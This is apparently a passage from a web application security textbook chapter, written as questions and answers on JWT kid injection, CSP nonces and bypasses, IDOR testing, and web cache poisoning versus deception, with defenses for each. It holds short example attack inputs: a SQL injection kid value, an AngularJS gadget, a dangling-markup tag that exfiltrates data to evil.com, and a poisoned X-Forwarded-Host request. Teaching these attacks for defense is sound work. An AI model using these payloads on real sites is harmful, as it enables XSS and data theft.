- KID SQL injection: if `kid` header value used in DB query: `"kid": "' UNION SELECT 'attacker_key'--"`

**Defense:**
```javascript
// Correct -- never trust alg from token
jwt.verify(token, publicKey, { algorithms: ['RS256'] })
// Library enforces algorithm; ignores alg in header
```

---

### Question 8: What is Content Security Policy and how do nonce-based CSP prevent XSS? What are the main bypass techniques?

**Answer:**

Content Security Policy (CSP) is an HTTP response header that tells the browser which resources are allowed to load on a page. It provides defense-in-depth against XSS: even if an attacker injects a script tag, the browser refuses to execute it if it doesn't match the policy.

**Nonce-based CSP:**
The server generates a cryptographically random value (nonce) per request and includes it both in the CSP header and in legitimate script tags:

```
# Response header:
Content-Security-Policy: script-src 'nonce-r4Nd0mV4Lu3' 'strict-dynamic'

# In HTML:
<script nonce="r4Nd0mV4Lu3">legitimate code here</script>  <- EXECUTES
<script>injected malicious code</script>                   <- BLOCKED (no nonce)
<script src="https://evil.com/malware.js"></script>        <- BLOCKED
```

The nonce must be: cryptographically random (128+ bits), unique per request, and not predictable. Since the attacker cannot predict the nonce, their injected scripts have no valid nonce and are blocked.

`strict-dynamic` allows nonce-trusted scripts to dynamically load additional scripts (enabling React, webpack bundles) without needing to allowlist every CDN.

**Bypass techniques:**

1. **JSONP on allowlisted domain:** If `script-src https://api.trusted.com`, and that domain has `GET /callback?fn=ATTACKER_CONTROLLED`, inject `<script src="https://api.trusted.com/callback?fn=malicious_code"></script>`. Browser allows it (trusted.com), but the JSONP wraps attacker's code.

2. **AngularJS gadget:** If AngularJS loaded from allowlisted CDN, `<div ng-app>{{constructor.constructor('alert(1)')()}}</div>` evaluates expressions. The template expression engine acts as eval().

3. **Open redirect on allowlisted domain:** `<script src="https://trusted.com/redirect?url=https://evil.com/js">` — initial URL is from trusted.com; redirect leads to evil.com script.

4. **Dangling markup:** When script injection is blocked but HTML injection works, steal data (CSRF tokens) via `<img src='https://evil.com/?data=` — the unclosed attribute consumes subsequent HTML content until the next quote.

**Why 'unsafe-inline' defeats CSP:** If CSP allows `'unsafe-inline'`, ALL inline scripts are permitted — including injected ones. This provides zero XSS protection. The only effective CSP for XSS defense uses nonces or hashes, never unsafe-inline.

---

### Question 9: Explain IDOR/BOLA vulnerabilities. How would you test for them systematically?

**Answer:**

Insecure Direct Object Reference (IDOR), also called Broken Object Level Authorization (BOLA) in API contexts, occurs when an application uses user-controllable input to access objects without verifying the requesting user is authorized to access that specific object. It is consistently the #1 vulnerability in OWASP's API Top 10.

**Simple example:**
```
GET /api/orders/10042 HTTP/1.1
Authorization: Bearer [alice's token]
-> Returns Alice's order (correct)

GET /api/orders/10043 HTTP/1.1
Authorization: Bearer [alice's token]
-> Returns Bob's order (IDOR -- Alice should not see Bob's order)
```

**Types:**
- **Horizontal privilege escalation:** Same role, different user. Alice reads Bob's data.
- **Vertical privilege escalation:** Lower role accesses higher-role objects. Regular user accesses admin endpoint.
- **GUID IDORs:** Object IDs are UUIDs instead of sequential integers — look random but may be leaked in other API responses (audit logs, notifications, related objects).
- **Chained IDOR:** API endpoint A reveals object IDs that are vulnerable in API endpoint B.

**Systematic testing methodology:**

1. **Create two accounts (A and B) at the same privilege level.**

2. **Collect all object IDs** visible to Account A: order IDs, user IDs, document IDs, report IDs — from every API response.

3. **Authenticate as Account B** and attempt to access every object ID collected from Account A's context.

4. **Automate with Burp Suite:** Use Burp's "Match and Replace" to swap Account A's session token with Account B's token, or use Autorize extension that automatically retests every request with a different session.

5. **Test all CRUD operations:** Not just GET — try PUT/PATCH/DELETE on other users' objects.

6. **Check indirect references:** If the application uses hashed IDs or opaque tokens, check if those hashes appear in logs, notifications, or other API responses (hash enumeration).

7. **Test parameter pollution:** `GET /api/orders?user_id=bob` even if the endpoint normally infers user from the token.

**Defense:**
Server-side authorization check for every object access — verify the authenticated user's identity matches the owner of the requested resource. Use random, non-guessable IDs (UUIDs v4) as defense-in-depth. Log all access for anomaly detection.

---

### Question 10: What is web cache poisoning? How does it differ from web cache deception?

**Answer:**

Both attacks involve web caches but exploit them in opposite ways, affecting different victims and requiring different conditions.

**Web Cache Poisoning:**
The attacker poisons the cache to deliver malicious content to all subsequent users who request the same cached resource.

**Mechanism:** Caches store responses based on a "cache key" — typically the URL and Host header. But many server-side behaviors are influenced by additional request headers that are NOT part of the cache key (called "unkeyed inputs"). If a server reflects an unkeyed header in its response, an attacker can inject a malicious value that gets cached and served to all users.

**Example:**
```
# Server reflects X-Forwarded-Host in script src URL
Request:
GET / HTTP/1.1
Host: legitimate.com
X-Forwarded-Host: attacker.com   <- unkeyed (not in cache key)

Response cached:
<script src="https://attacker.com/analytics.js"></script>

# Subsequent users request GET / -- receive poisoned response
# attacker.com/analytics.js executes for all users -> mass XSS
```

Common unkeyed headers: `X-Forwarded-Host`, `X-Forwarded-Port`, `X-Original-URL`, `X-Rewrite-URL`, `X-Forwarded-Scheme`.

Impact: Affects ALL users who receive the cached response. A poisoned homepage can affect millions.

**Web Cache Deception:**
The attacker tricks the cache into storing an authenticated user's private response, then retrieves it unauthenticated.

**Mechanism:** Attacker sends victim a URL with a path suffix the application ignores but the cache treats as cacheable:
```
Victim visits: https://bank.com/account/profile/nonexistent.css

Application logic: Ignores .css suffix -> returns authenticated profile page
Cache logic: .css = static file -> cache it!
Cache stores: authenticated profile content

Attacker then fetches: https://bank.com/account/profile/nonexistent.css
-> Gets victim's profile from cache without authentication
```

**Key differences:**

| Aspect | Cache Poisoning | Cache Deception |
|--------|----------------|-----------------|
| Goal | Deliver malicious content to many users | Steal one user's private content |
| Who triggers the poison | Attacker | Victim (tricked via link) |
| Who is affected | All users of cached resource | Attacker gets victim's data |
| Attack direction | Modify cache content | Read cached private content |
| Impact | Mass XSS / open redirect | PII theft, credential theft |
| Condition | Server has unkeyed input reflection | Cache/app disagree on cacheability |

**Defense for Poisoning:** Add `Vary` header for all inputs that affect the response; strip unrecognized headers at CDN/WAF; `Cache-Control: no-store` for responses with sensitive content.

**Defense for Deception:** Ensure cache and application agree on what is cacheable; validate path extensions server-side; return `Cache-Control: no-store` for authenticated content; don't serve authenticated content for arbitrary path suffixes.

---

*End of Chapter 5: Web Application Security Fundamentals*

---

> "Security is not a product, but a process. The web application you deploy today is not the same web application you will be defending tomorrow."
